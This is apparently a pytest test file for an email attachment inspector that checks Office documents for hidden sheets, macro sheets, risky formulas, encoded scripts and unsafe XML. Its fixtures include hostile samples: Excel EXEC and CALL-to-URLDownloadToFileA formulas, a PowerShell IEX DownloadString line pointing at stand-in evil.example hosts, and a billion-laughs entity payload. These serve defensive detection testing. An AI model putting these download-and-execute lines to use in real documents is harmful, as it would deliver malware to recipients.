"""Office attachment inspection: precision (no namespace noise), worksheet content, encoded payloads, safe XML.

Expectations were written before the implementation, from an analyst's point of view."""
import base64

import pytest

from engine.attachment_inspector import InspectLimits, inspect_archive
from engine.inspect_runner import run_in_process, run_isolated, validate_result
from engine.inspection import inspection_findings
from tests import office_fixtures as of

MZ = b"MZ\x90\x00" + b"\x00" * 60 + b"This program cannot be run in DOS mode" + b"\x00" * 100

NAMESPACE_HOSTS = ("schemas.openxmlformats.org", "schemas.microsoft.com", "w3.org", "purl.org", "openxmlformats.org")


def rules(r):
    return {f.rule_id for f in inspection_findings({"attachment:1": {**r, "filename": "x", "attachment_sha256": "a" * 64}})}


def findings(r):
    return inspection_findings({"attachment:1": {**r, "filename": "x", "attachment_sha256": "a" * 64}})


def member(r, path):
    return next(m for m in r["members"] if m["path"] == path)


# --------------------------------------------------- 1. no XML namespace noise
@pytest.mark.parametrize("data", [of.docx(), of.xlsx()], ids=["docx", "xlsx"])
def test_benign_office_files_produce_no_namespace_indicators_and_no_findings(data):
    r = inspect_archive(data)
    blob = " ".join(r["iocs"]["urls"] + r["iocs"]["domains"])
    assert not any(h in blob for h in NAMESPACE_HOSTS), r["iocs"]
    assert r["iocs"]["urls"] == [] and r["iocs"]["domains"] == []
    assert rules(r) == set(), rules(r)


def test_namespace_noise_is_filtered_even_from_unparseable_xml():
    bad = '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:t>see http://c2.evil.example/x'
    r = inspect_archive(of.docx(extra={"word/document.xml": bad}))
    assert r["iocs"]["urls"] == ["http://c2.evil.example/x"]


# ------------------------------------------------- 4. member-name flag precision
def test_office_internal_names_are_not_flagged_as_double_extensions():
    r = inspect_archive(of.docx())
    for m in r["members"]:
        assert not {"multiple_extensions", "double_extension"} & set(m["flags"]), (m["path"], m["flags"])


@pytest.mark.parametrize("name,flagged", [("invoice.pdf.exe", True), ("scan.docx.js", True), ("photos.jpg.zip", True),
                                           ("report.v2.final.pdf", False), ("archive.tar.gz", False), ("doc.xml.rels", False)])
def test_double_extension_flag_only_for_disguises(name, flagged):
    m = inspect_archive(of._zip({name: MZ if name.endswith((".exe",)) else b"data"}))["members"][0]
    assert ("double_extension" in m["flags"]) is flagged, m["flags"]
    assert "multiple_extensions" not in m["flags"]


# ----------------------------------------------------- relationship precision
def test_ordinary_hyperlink_is_an_indicator_but_not_remote_content():
    r = inspect_archive(of.docx(doc_rels=(("rId9", "hyperlink", "https://www.example.org/report", True),)))
    assert r["iocs"]["urls"] == ["https://www.example.org/report"]
    assert "INS-005" not in rules(r)


@pytest.mark.parametrize("rtype", ["attachedTemplate", "oleObject", "frame", "subDocument"])
def test_remote_template_and_object_loading_is_still_flagged(rtype):
    r = inspect_archive(of.docx(doc_rels=(("rId9", rtype, "http://evil.example/t.dotm", True),)))
    assert "INS-005" in rules(r) and "http://evil.example/t.dotm" in r["iocs"]["urls"]


# ------------------------------------------------------- 2. worksheet content
def test_cell_text_is_extracted_for_indicators():
    r = inspect_archive(of.xlsx(cells=["Region", "Contact panel at http://c2.evil.example/panel", "ops@evil.example"]))
    assert "http://c2.evil.example/panel" in r["iocs"]["urls"] and "evil.example" in r["iocs"]["domains"]
    assert "ops@evil.example" in r["iocs"]["emails"]


def test_hidden_and_very_hidden_sheets():
    r = inspect_archive(of.xlsx(sheets=[("Data", "visible"), ("Notes", "hidden"), ("Payload", "veryHidden")]))
    office = r["office"]
    assert office["hidden_sheets"] == ["Notes"] and office["very_hidden_sheets"] == ["Payload"]
    f = [x for x in findings(r) if x.rule_id == "INS-013"]
    assert len(f) == 1 and f[0].severity.value == "medium"            # very hidden is deliberate concealment
    r2 = inspect_archive(of.xlsx(sheets=[("Data", "visible"), ("Notes", "hidden")]))
    assert [x.severity.value for x in findings(r2) if x.rule_id == "INS-013"] == ["low"]


def test_excel4_macro_sheet():
    r = inspect_archive(of.xlsx(macrosheet='EXEC("cmd /c calc")'))
    assert r["office"]["macro_sheets"] == ["xl/macrosheets/sheet1.xml"]
    assert "INS-014" in rules(r)


@pytest.mark.parametrize("formula,sev", [('WEBSERVICE("http://evil.example/x")', "medium"), ('HYPERLINK("http://evil.example/y","Open")', "medium"),
                                          ('CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"http://evil.example/z","c:\\x.exe",0,0)', "high"),
                                          ('EXEC("powershell -nop")', "high")])
def test_risky_formulas(formula, sev):
    r = inspect_archive(of.xlsx(formulas=[formula]))
    f = [x for x in findings(r) if x.rule_id == "INS-015"]
    assert f and f[0].severity.value == sev
    assert any("evil.example" in u for u in r["iocs"]["urls"]) or "EXEC" in formula


def test_ordinary_formulas_are_not_flagged():
    r = inspect_archive(of.xlsx(formulas=["SUM(A1:A9)", 'IF(B2>0,"ok","check")', "VLOOKUP(A2,Data!A:B,2,FALSE)"]))
    assert "INS-015" not in rules(r)


def test_external_workbook_link_is_reported():
    r = inspect_archive(of.xlsx(external_link="http://evil.example/book.xlsx"))
    assert r["office"]["external_links"] == ["http://evil.example/book.xlsx"]
    assert "INS-015" in rules(r) and "http://evil.example/book.xlsx" in r["iocs"]["urls"]


def test_document_metadata_is_recorded():
    r = inspect_archive(of.docx(creator="Alex Example", company="Example Corp"))
    md = r["office"]["metadata"]
    assert md["creator"] == "Alex Example" and md["last_modified_by"] == "Alex Example" and md["company"] == "Example Corp"
    assert md["application"] == "Microsoft Office Word"


def test_word_body_text_is_scanned():
    r = inspect_archive(of.docx(text="Payment portal: https://pay.evil.example/login"))
    assert r["iocs"]["urls"] == ["https://pay.evil.example/login"]


# ------------------------------------------------------ 3. encoded payloads
def test_base64_script_in_a_cell_is_decoded_and_its_indicators_extracted():
    r = inspect_archive(of.xlsx(cells=["Notes", of.b64(of.PS_PAYLOAD)]))
    dec = [d for m in r["members"] for d in m.get("decoded", [])]
    assert dec and dec[0]["type"] == "text" and {"download call", "invoke-expression"} <= set(dec[0]["script_markers"])
    assert "http://stage2.evil.example/p.ps1" in r["iocs"]["urls"]
    f = [x for x in findings(r) if x.rule_id == "INS-012"]
    assert f and f[0].severity.value == "medium"
    assert dec[0]["text"] == of.PS_PAYLOAD                               # a bounded preview is kept for the analyst
    big = inspect_archive(of._zip({"long.txt": of.b64("http://x.evil.example/ " + "A long decoded line. " * 200)}))
    t = member(big, "long.txt")["decoded"][0]["text"]
    assert len(t) <= 1003 and t.endswith("...")


def test_base64_executable_is_high_severity():
    txt = "header\n" + base64.b64encode(MZ).decode() + "\nfooter"
    r = inspect_archive(of._zip({"readme.txt": txt}))
    dec = member(r, "readme.txt")["decoded"]
    assert dec[0]["type"].startswith("windows-executable") and len(dec[0]["sha256"]) == 64
    assert [x.severity.value for x in findings(r) if x.rule_id == "INS-012"] == ["high"]


def test_nested_base64_is_followed_one_more_level():
    inner = of.b64("powershell -enc stuff; IEX (New-Object Net.WebClient).DownloadString('http://deep.evil.example/a')")
    r = inspect_archive(of._zip({"a.txt": of.b64("layer one wrapper text " + inner)}))
    assert "http://deep.evil.example/a" in r["iocs"]["urls"]


@pytest.mark.parametrize("text", [
    "a" * 200,                                                   # long run of one letter
    "0123456789abcdef" * 8,                                      # hex hash
    "https://example.org/" + "A" * 70,                           # part of a URL path
    base64.b64encode(bytes(range(256)) * 2).decode(),           # random-looking binary that decodes to nothing meaningful
])
def test_base64_lookalikes_do_not_create_findings(text):
    r = inspect_archive(of._zip({"notes.txt": text}))
    assert "INS-012" not in rules(r)


def test_tokens_inside_urls_are_not_decoded():
    """Long tokens in link paths or query strings (sign-in tokens, tracking IDs) are routine; decoding them would invent findings."""
    token = of.b64('{"iss":"https://login.example.com/tenant","aud":"app","exp":1700000000,"sub":"user-1234567890"}').rstrip("=")
    r = inspect_archive(of._zip({"links.txt": f"Open https://portal.example.org/sso/{token} or https://portal.example.org/?t={token}"}))
    assert member(r, "links.txt")["decoded"] == [] and "INS-012" not in rules(r)


def test_embedded_image_base64_in_xml_is_not_alarming():
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(200))
    r = inspect_archive(of.docx(extra={"word/media/img.xml": f"<img>{base64.b64encode(png).decode()}</img>"}))
    assert "INS-012" not in rules(r)


def test_decoding_is_bounded():
    blobs = "\n".join(of.b64(f"http://n{i}.evil.example/x " + "pad " * 20) for i in range(60))
    r = inspect_archive(of._zip({"many.txt": blobs}))
    assert len(member(r, "many.txt")["decoded"]) <= 10
    assert any("encoded" in n for n in r["notes"])


# ------------------------------------------------------------ safe XML
def test_xml_with_entities_is_refused_but_still_scanned_as_plain_text():
    billion = ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">]>'
               '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>&lol2; http://c2.evil.example/q</t></si></sst>')
    r = inspect_archive(of.xlsx(extra={"xl/sharedStrings.xml": billion}))
    m = member(r, "xl/sharedStrings.xml")
    assert "xml_dtd_refused" in m["flags"]
    assert "http://c2.evil.example/q" in r["iocs"]["urls"]


# ------------------------------------------------- isolation and the whitelist
def test_new_fields_survive_the_isolated_process_and_its_output_whitelist():
    data = of.xlsx(cells=["x", of.b64(of.PS_PAYLOAD)], sheets=[("A", "visible"), ("B", "veryHidden")], macrosheet='EXEC("x")',
                   creator="Alex Example")
    iso = run_isolated(data, "book.xlsx")
    iso.pop("isolation")
    assert iso == run_in_process(data, "book.xlsx")
    assert iso["office"]["very_hidden_sheets"] == ["B"] and iso["office"]["metadata"]["creator"] == "Alex Example"
    assert any(m.get("decoded") for m in iso["members"])


def test_whitelist_bounds_hostile_office_fields():
    evil = {"status": "inspected", "members": [{"path": "x", "decoded": [{"type": "t" * 500, "size": "big", "sha256": "z",
                                                                          "script_markers": list(range(99)), "iocs": 7}] * 50}],
            "office": {"metadata": {"creator": "c" * 5000, "evil": {"nested": 1}}, "very_hidden_sheets": ["s" * 900] * 900,
                       "risky_formulas": [{"function": "EXEC", "formula": "f" * 9000}] * 900, "unexpected": "x"}}
    out = validate_result(evil, InspectLimits())
    d = out["members"][0]["decoded"]
    assert len(d) == 10 and len(d[0]["type"]) <= 80 and d[0]["size"] == 0 and d[0]["sha256"] is None
    o = out["office"]
    assert len(o["metadata"]["creator"]) <= 200 and "evil" not in o["metadata"] and "unexpected" not in o
    assert len(o["very_hidden_sheets"]) <= 50 and len(o["risky_formulas"]) <= 50 and len(o["risky_formulas"][0]["formula"]) <= 300


# ---------------------------------------------------------- reporting
def test_redacted_export_masks_document_author_fields(settings, repo):
    from config.user_config import UserConfig
    from engine.pipeline import analyze_eml
    from engine.redaction import redact_report
    from tests.builders import make
    raw = make([("From", "a@example.org"), ("Subject", "x")], body="x",
               attachments=[(of.docx(creator="Alex Example", company="Example Corp"), "application", "octet-stream", "r.docx")])
    res = analyze_eml(raw, "x.eml", settings, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    assert res.report["inspection"]["results"]["attachment:1"]["office"]["metadata"]["creator"] == "Alex Example"
    red = redact_report(repo.get_by_reference(res.reference))
    blob = str(red)
    assert "Alex Example" not in blob and "Example Corp" not in blob
